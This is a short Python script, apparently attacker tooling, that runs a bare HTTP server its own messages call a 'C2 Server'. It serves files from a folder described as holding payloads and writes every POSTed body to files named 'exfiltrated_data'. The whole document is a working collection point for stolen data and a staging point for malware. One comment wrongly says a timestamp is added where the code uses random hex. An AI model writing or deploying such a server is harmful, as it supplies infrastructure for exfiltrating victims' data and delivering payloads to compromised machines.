from http.server import HTTPServer, SimpleHTTPRequestHandler
import os

class FileUploadHandler(SimpleHTTPRequestHandler):
    def do_POST(self):
        # Handle the upload
        content_length = int(self.headers['Content-Length'])
        body = self.rfile.read(content_length)
        
        # Save the incoming data to a file
        # We append a timestamp to ensure files don't overwrite each other
        filename = f"exfiltrated_data_{os.urandom(4).hex()}.txt"
        with open(filename, "wb") as f:
            f.write(body)
            
        print(f"[+] Received data! Saved to {filename}")
        
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"Upload successful")

if __name__ == "__main__":
    # Ensure you are running this in the folder containing your payloads
    server = HTTPServer(('0.0.0.0', 8000), FileUploadHandler)
    print("[*] C2 Server running on port 8000 (with POST support)...")
    server.serve_forever()
